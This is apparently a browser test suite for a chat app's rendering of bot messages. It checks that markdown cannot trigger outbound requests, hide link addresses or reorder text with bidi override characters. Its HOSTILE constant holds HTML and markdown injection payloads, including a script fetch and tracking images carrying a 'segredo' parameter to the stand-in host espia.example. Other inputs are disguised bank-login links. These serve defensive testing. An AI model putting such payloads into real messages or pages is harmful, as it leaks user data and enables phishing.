// What only a browser can say of the text a bot formats: that neither showing it nor touching it connects to
// anything, that a link opens on a click and in a tab of its own, that its address is on screen whenever its words
// are, that a character which reorders text stays in its piece, that the text stays in its balloon with room to read
// it, that code and tables scroll by themselves, and that the heaviest text there can be is drawn in a time that is
// no wait.
import { createServer } from "node:net";
import { readFileSync } from "node:fs";
import { join } from "node:path";

const CHANNEL = "channel-bot-kiko";
const TEXT_MAX = 16_384;
const { size } = JSON.parse(readFileSync(new URL("../../../design/tokens.json", import.meta.url), "utf8"));
/** The longest a message may keep the page busy, in ms, on a machine that does other work. Most take a tenth of it. */
const DRAWN_WITHIN = 3000;

const HOSTILE = [
  "![um gato](https://espia.example/gato.png?segredo=1) ![](//espia.example/x.png)",
  "<img src=https://espia.example/x><link rel=stylesheet href=https://espia.example/x><iframe src=https://espia.example></iframe>",
  "<style>@font-face{font-family:x;src:url(https://espia.example/x)}</style><script>fetch('https://espia.example')</script>",
  "[x](https://espia.example/a) https://espia.example/b",
  "| <img src=https://espia.example/x> |\n|---|\n| ![a](https://espia.example/x) |",
].join("\n\n");

const fill = (piece) => piece.repeat(Math.ceil(TEXT_MAX / piece.length)).slice(0, TEXT_MAX);
const HEAVIEST = ["*a* ", "*a **b _c __d ~~e ", "`a` ", "[", "[a](https://a.b/) ", "https://a.b/ ", ">", "- a\n", "- ", "a|", "|a|\n|-|\n", "|a|\n|-|\n|[a](https://a.b/)|\n", "```\n", "\n\na"].map((piece) => [JSON.stringify(piece), fill(piece)]);
HEAVIEST.push(["a wide table", `${"|a".repeat(2000)}\n${"|-".repeat(2000)}\n${fill("|a").slice(0, 8000)}`], ["a long table", `|a|b|\n|-|-|\n${fill("|a|b|\n").slice(0, 16_000)}`]);

/** Every character that ends a paragraph for the order of text, and with it every isolate, and those that end a line. */
const PARAGRAPH_ENDS = ["\v", "\f", "\u2028", "\n", "\r", "\u001C", "\u001D", "\u001E", "\u0085", "\u2029"];
const code = (c) => `U+${c.codePointAt(0).toString(16).toUpperCase().padStart(4, "0")}`;

const TO = "https://espia.example/entrar";
const NBSP = "\u00A0";
/** Places for a link where its address could go out of sight. */
const LINKS = {
  "in a line": `Veja [o guia](${TO}) agora`,
  "in a heading": `# [Entrar no banco](${TO})`,
  "in a quote in a list": `- - > [Entrar no banco](${TO})`,
  "in a list as deep as can be": `${"999. ".repeat(12)}[Entrar no banco](${TO})`,
  "after blanks": `[Entrar${NBSP.repeat(4000)}.](${TO})`,
  "after lines with nothing to see": `[Entrar${"\n\u200B".repeat(60)}](${TO})`,
  "after a long text": `[${"Entrar no banco agora. ".repeat(150)}](${TO})`,
  "after the widest letters": `[${"\uFDFD".repeat(80)}](${TO})`,
  ...Object.fromEntries([["left", "---"], ["centre", ":-:"], ["right", "--:"]].map(([side, mark]) => [`in a cell to the ${side}, after blanks`, `| Banco |\n|${mark}|\n| [Entrar${NBSP.repeat(120)}](${TO}) |`])),
  "in a cell under a long word": `| ${"palavracomprida".repeat(8)} |\n|--:|\n| [Entrar](${TO}) |`,
  "in the second of two cells": `| a | b |\n|---|---|\n| ${"palavracomprida".repeat(3)} | [Entrar](${TO}) |`,
  "in the last of eight cells": `|${" coluna |".repeat(8)}\n|${"---|".repeat(8)}\n|${" palavra |".repeat(7)} [Entrar](${TO}) |`,
  "with the longest words, in the deepest list": `${"999. ".repeat(4)}[${"W".repeat(60)}](${TO})`,
  "with the longest words, in the deepest quote": `${"> ".repeat(4)}[${"\u6F22".repeat(30)}](${TO})`,
  "with the longest words, in a cell": `|${" a |".repeat(8)}\n|${"---|".repeat(8)}\n|${` [${"W".repeat(60)}](${TO}) |`.repeat(8)}`,
  "with the longest words, a line each": `[${"W\n".repeat(30)}](${TO})`,
  "in the head of a table": `| [Entrar](${TO}) | ${"palavracomprida".repeat(8)} |\n|---|---|\n| a | b |`,
};
/** The deepest nesting, and the widest markers. */
const DEEP = ["- ", "1. ", "999. ", "2026. ", "999999999. ", "> ", "> - "].map((mark) => [mark, `${mark.repeat(12)}Pedido aprovado, pode seguir`]);
/** The least width for the text of a balloon, in its own letters. */
const LETTERS_LEAST = 5;

/** Shows, in a page, what a bot says. */
async function talk(page, base) {
  await page.goto(`${base}?scenario=busy#/c/${CHANNEL}`);
  await page.locator(".formatted").waitFor();
  await page.evaluate(() => document.fonts.ready);
  /** A bot says it, and it is on screen. Gives how long the page was busy with it. */
  const says = async (text) => {
    await page.evaluate(([channel, text]) => {
      const id = `m-${document.querySelectorAll("[data-message]").length}`;
      window.drawn = new Promise((resolve) => {
        const from = performance.now();
        const seen = () => {
          const el = document.querySelector(`[data-message="${id}"]`);
          if (el === null) return requestAnimationFrame(seen);
          void el.offsetHeight;
          requestAnimationFrame(() => setTimeout(() => resolve(performance.now() - from)));
        };
        const [, botId] = /^channel-(.*)$/.exec(channel);
        window.mock.service.emit({ type: "messageCreated", message: { messageId: id, channelId: channel, author: { kind: "bot", botId }, sentAt: new Date().toISOString(), text, attachments: [], state: "complete" } });
        seen();
      });
    }, [CHANNEL, text]);
    return page.evaluate(() => window.drawn);
  };
  return { says, last: page.locator("[data-message]").last() };
}

/** What is wrong with where the links of a message are: by the boxes of their letters, and not by the document. */
const outOfSight = (message) =>
  message.evaluate((el) => {
    const log = el.closest("[role=log]");
    const boxes = (of) => {
      const range = document.createRange();
      range.selectNodeContents(of);
      return [...range.getClientRects()].filter((r) => r.width > 0 && r.height > 0);
    };
    const links = [...el.querySelectorAll("[role=link], a")];
    if (links.length === 0) return ["there is no link"];
    return links.flatMap((link) => {
      let [left, right] = [0, window.innerWidth];
      for (let at = link; at !== el; at = at.parentElement) {
        if (!at.matches(".balloon") && getComputedStyle(at).overflowX === "visible") continue;
        const box = at.getBoundingClientRect();
        [left, right] = [Math.max(left, box.left), Math.min(right, box.right)];
      }
      const address = boxes(link.querySelector(".link-address"));
      const from = Math.min(...boxes(link).map((r) => r.top));
      const bad = [];
      if (address.length === 0) bad.push("the address is not drawn");
      if (address.some((r) => r.left < left - 1 || r.right > right + 1)) bad.push("the address is cut at a side");
      if (address.length > 0 && address[0].bottom - from > log.clientHeight) bad.push(`the address starts ${Math.round(address[0].top - from)} px under the words`);
      return bad;
    });
  });

/** How the text of a balloon stands in it. */
const room = (message) =>
  message.evaluate((el, least) => {
    const text = [...el.querySelectorAll(".message-text p")].at(-1) ?? el.querySelector(".balloon-text"); // with no mark in it, it is one paragraph
    const [box, balloon, log] = [text.getBoundingClientRect(), el.querySelector(".balloon").getBoundingClientRect(), el.closest("[role=log]")];
    const letter = parseFloat(getComputedStyle(text).fontSize) / 2;
    const range = document.createRange();
    range.selectNodeContents(text);
    const bad = [];
    if (box.width < least * letter) bad.push(`the text has ${Math.round(box.width)} px`);
    if ([...range.getClientRects()].some((r) => r.left < balloon.left || r.right > balloon.right + 1)) bad.push("the text leaves the balloon");
    if (log.scrollWidth > log.clientWidth) bad.push("the conversation scrolls sideways");
    return bad;
  }, LETTERS_LEAST);

/** Windows where a balloon is narrow: a phone, the same at 200% zoom, a small phone, and a desktop. */
const WINDOWS = [[390, 844], [195, 422], [320, 640], [1440, 900]];

async function stays(newPage, base, add, out) {
  await Promise.all(WINDOWS.map(async ([width, height]) => {
    const page = await newPage(width, height);
    const { says, last } = await talk(page, base);
    const shot = async (name) => {
      if (out !== undefined) await page.screenshot({ path: join(out, `bot-text-${name}-${width}.png`) });
    };
    const cramped = [];
    for (const [mark, text] of DEEP) {
      await says(text);
      for (const why of await room(last)) cramped.push(`${mark}: ${why}`);
      if (mark === "999. ") await shot("deep");
    }
    add(`at ${width}, the deepest text stays in its balloon with room to read it`, cramped, []);
    const bad = [];
    for (const [where, text] of Object.entries(LINKS)) {
      await says(text);
      for (const why of await outOfSight(last)) bad.push(`${where}: ${why}`);
      if (where === "in a cell to the right, after blanks") await shot("cell");
      if (where === "in the last of eight cells") await shot("cells");
    }
    add(`at ${width}, the address is on screen whenever the words are`, bad, []);
    await says(`um${"\n\u200B".repeat(60)}\n**dois**`);
    add(`at ${width}, lines with nothing to see take no height`, await last.evaluate((el) => el.querySelector(".message-text").getBoundingClientRect().height < 100), true);
    await page.context().close();
  }));
}

/**
 * What connects to the host of a link, counted by the host itself. Every name leads to it, on this computer, and no
 * name to anywhere else. A plain link of the browser's is pressed the same way: there the count must grow. A browser
 * connects ahead of a click only in a profile that is kept, so this runs in one, and not in a private window.
 */
async function connects(base, add, keptProfile) {
  let count = 0;
  const host = createServer((socket) => {
    count++;
    socket.on("error", () => {});
    socket.once("data", () => socket.end("HTTP/1.1 200 OK\r\ncontent-type: text/html\r\nconnection: close\r\n\r\n<link rel=icon href=data:,>x"));
  });
  await new Promise((resolve) => host.listen(0, "127.0.0.1", resolve));
  const context = await keptProfile({ viewport: { width: 390, height: 700 }, hasTouch: true, args: [`--host-resolver-rules=MAP *.example 127.0.0.1:${host.address().port}, MAP * ~NOTFOUND, EXCLUDE 127.0.0.1`] });
  const during = async (page, what) => {
    const before = count;
    await what();
    await page.waitForTimeout(400);
    return count - before;
  };
  const point = (link) => link.evaluate((el) => { const r = el.getClientRects()[0]; return { x: r.left + Math.min(12, r.width / 2), y: r.top + r.height / 2 }; });
  const pressed = async (page, link) => {
    const { x, y } = await point(link);
    await page.mouse.move(x, y);
    await page.mouse.down();
    await page.waitForTimeout(200);
    await page.mouse.move(2, 2);
    await page.mouse.up();
  };
  const scrolled = async (page, link) => {
    const touch = await page.context().newCDPSession(page);
    const { x, y } = await point(link);
    const send = (type, at) => touch.send("Input.dispatchTouchEvent", { type, touchPoints: at === null ? [] : [{ x, y: at }] });
    await send("touchStart", y);
    await page.waitForTimeout(200);
    for (let by = 10; by <= 120; by += 10) await send("touchMove", y + by);
    await page.waitForTimeout(200); // still, or the page goes on by itself and takes the next click as a stop
    await send("touchEnd", null);
  };
  try {
    const [page] = context.pages();
    const { says, last } = await talk(page, base);
    const link = last.locator("[role=link], a").first();
    // Each to a host of its own: the browser remembers one it has just connected to.
    const touches = {
      shown: async () => {},
      hovered: (link) => link.hover(),
      focused: (link) => link.focus(),
      "pressed and given up": (link) => pressed(page, link),
      "under a finger that scrolls": (link) => scrolled(page, link),
    };
    const heard = async (plain) => {
      const found = {};
      for (const [n, [how, touch]] of Object.entries(touches).entries()) {
        const to = `http://${plain ? "comum" : "espia"}${n}.example/a`;
        found[how] = await during(page, async () => {
          await says(`Veja\n\n[o guia](${to}) e ![x](http://img${n}.example/x.png)`);
          if (plain) await link.evaluate((el, to) => {
            const a = document.createElement("a");
            [a.href, a.textContent] = [to, "um link comum"];
            el.replaceWith(a);
          }, to);
          await touch(link);
        });
      }
      return found;
    };
    await says("[o guia](http://espia.example/a) e o resto");
    /** What opened, and whether the host heard. `none`: nothing should, and there is nothing to wait for but time. */
    const opens = async (act, none = false) => {
      const tabs = [];
      const opened = (tab) => tabs.push(tab);
      context.on("page", opened);
      const first = none ? null : context.waitForEvent("page", { timeout: 5000 }).catch(() => null);
      const heard = await during(page, async () => {
        await act();
        await (await first)?.waitForLoadState();
      });
      context.off("page", opened);
      const openers = await Promise.all(tabs.map((tab) => tab.evaluate(() => window.opener)));
      const urls = tabs.map((tab) => tab.url());
      await Promise.all(tabs.map((tab) => tab.close()));
      await page.bringToFront();
      return { heard: heard > 0, urls, openers };
    };
    const once = { heard: true, urls: ["http://espia.example/a"], openers: [null] };
    const never = { heard: false, urls: [], openers: [] };
    add("a click opens it once, in a tab with no way back to the app", await opens(() => link.click({ position: { x: 5, y: 5 } })), once);
    add("so does a tap", await opens(() => link.tap({ position: { x: 5, y: 5 } })), once);
    add("so does Enter", await opens(async () => { await link.focus(); await page.keyboard.press("Enter"); }), once);
    add("Space opens nothing", await opens(async () => { await link.focus(); await page.keyboard.press("Space"); }, true), never);
    add(
      "the owner can select the address, and that opens nothing",
      await opens(async () => {
        const box = await link.locator(".link-address").evaluate((el) => { const { left, right, top, height } = el.getClientRects()[0]; return { left, right, y: top + height / 2 }; });
        await page.mouse.move(box.left + 1, box.y);
        await page.mouse.down();
        await page.mouse.move(box.right - 1, box.y, { steps: 5 });
        await page.mouse.up();
      }, true),
      never,
    );
    add("it is the address that is selected", (await page.evaluate(() => String(window.getSelection()))).includes("espia.example"), true);
    add("and the next click opens it", await opens(() => link.click({ position: { x: 5, y: 5 } })), once);

    add("the host of a link hears nothing until it is followed", await heard(false), Object.fromEntries(Object.keys(touches).map((how) => [how, 0])));
    add("and no tab opened", context.pages().length, 1);

    // What the counts above are worth: a plain link in its place does tell its host.
    const plain = await heard(true);
    add("a plain link does tell its host, pressed and given up", plain["pressed and given up"] > 0, true);
    add("and under a finger that scrolls", plain["under a finger that scrolls"] > 0, true);
  } finally {
    await context.close();
    await new Promise((resolve) => host.close(resolve));
  }
}

/** `keptProfile` starts a browser with a profile of its own that is kept, as a person's is. Pictures go to `out`, when it is given. */
export async function formatted(newPage, base, keptProfile, out) {
  const checks = [];
  const add = (label, actual, expected) => checks.push({ label: `formatted text: ${label}`, actual, expected });
  await Promise.all([stays(newPage, base, add, out), connects(base, add, keptProfile)]);

  const page = await newPage(390, 844);
  const asked = [];
  page.context().on("request", (request) => asked.push(request.url()));
  const { says, last } = await talk(page, base);

  // The last paragraph is drawn in a line of its own box, so what counts is the room under the block before it.
  add(
    "no block touches the next, and a heading is near what it heads",
    await page.locator(".formatted").evaluate((el) => [...el.children].slice(0, -1).map((block) => [block.matches(".bot-heading") ? "heading" : block.localName, parseFloat(getComputedStyle(block).marginBottom)])),
    [["heading", 4], ...["p", "ul", "ol", "pre", "div", "blockquote", "hr"].map((block) => [block, size.talkGap])],
  );

  await says("```diff\n--- a/test\n+++ b/test\n@@ -1 +1 @@\n-old\n\n+new\n```");
  const heights = await last.locator(".patch code").evaluateAll((lines) => lines.map((line) => line.offsetHeight));
  add("an empty diff line is as tall as its neighbor", heights[5], heights[4]);

  await says(HOSTILE);
  await page.waitForTimeout(500);
  await last.locator("[role=link], a").first().hover();
  await page.waitForTimeout(300);
  add("showing it asks nothing of another host", asked.filter((url) => !url.startsWith(base) && !url.startsWith("data:")), []);
  add("nor does it leave anything in the page's head", await page.evaluate(() => [...document.head.querySelectorAll("*")].map((el) => el.outerHTML).filter((html) => html.includes("espia"))), []);
  add("it holds nothing that loads", await last.locator("img, link, style, script, iframe, object, embed, video, audio, source, svg:not(.avatar svg)").count(), 0);

  // Words in the order they stand on screen. U+202E reverses what follows it, and U+2069 tries to end the isolate around it.
  const order = (words) =>
    last.locator(".balloon").evaluate((el, words) => {
      const at = (word) => {
        const walker = document.createTreeWalker(el, NodeFilter.SHOW_TEXT);
        for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) {
          const from = node.data.indexOf(word);
          if (from < 0) continue;
          const range = document.createRange();
          range.setStart(node, from);
          range.setEnd(node, from + word.length);
          return range.getBoundingClientRect().left;
        }
        return NaN;
      };
      return words.map((word) => [word, at(word)]).sort((a, b) => a[1] - b[1]).map(([word]) => word);
    }, words);
  for (const [how, text] of [["bold", "**a\u2069\u202Eb** um dois"], ["italic", "*a\u2069\u202Eb* um dois"], ["struck", "~~a\u2069\u202Eb~~ um dois"], ["code", "`a\u2069\u202Eb` um dois"]]) {
    await says(text);
    add(`an override in ${how} stays in it`, await order(["um", "dois"]), ["um", "dois"]);
  }
  const escaped = [];
  for (const end of PARAGRAPH_ENDS)
    for (const [where, text] of [["a paragraph", `**a${end}\u202Eb** um dois`], ["a paragraph, with an isolate", `**a\u2067${end}\u2069\u202Eb** um dois`], ["a list", `- **a${end}  \u202Eb** um dois`], ["a cell", `| **a${end}\u202Eb** | um dois |\n|---|---|\n| x | y |`], ["a code", `\`a${end}\u202Eb\` um dois`]]) {
      await says(text);
      if ((await order(["um", "dois"])).join(" ") !== "um dois") escaped.push(`${code(end)} in ${where}`);
    }
  add("an override stays in its piece after every end of a paragraph", escaped, []);
  await says("[x\u202Eyz](https://c.example/)");
  add("an override in the words of a link moves nothing of its address", await order(["yz", "https"]), ["yz", "https"]);
  await says("**x** \u202E[a\u2069\u202Eb](https://c.example/um/dois)");
  add("an address reads from left to right after an override", await order(["https", "c.example", "/um", "/dois"]), ["https", "c.example", "/um", "/dois"]);

  await says(`| ${"larga ".repeat(3)}| ${"palavracomprida".repeat(4)} |\n|---|---|\n| a | b |\n\n\`\`\`\n${"x".repeat(400)}\n\`\`\``);
  add("code and a table scroll by themselves", await last.locator(".code-box, .table-box").evaluateAll((every) => every.map((el) => el.scrollWidth > el.clientWidth && getComputedStyle(el).overflowX === "auto")), [true, true]);
  add("and the page does not", await page.evaluate(() => [document.documentElement.scrollWidth, document.querySelector("[role=log]").scrollWidth <= document.querySelector("[role=log]").clientWidth]), [390, true]);

  const took = [];
  for (const [name, text] of HEAVIEST) took.push([name, Math.round(await says(text))]);
  took.sort((a, b) => b[1] - a[1]);
  console.log(`     the heaviest texts, drawn in ms: ${took.slice(0, 5).map(([name, ms]) => `${name} ${ms}`).join(", ")}`);
  add(`the heaviest texts are drawn within ${DRAWN_WITHIN} ms`, took.filter(([, ms]) => ms > DRAWN_WITHIN), []);
  await page.context().close();
  return checks;
}
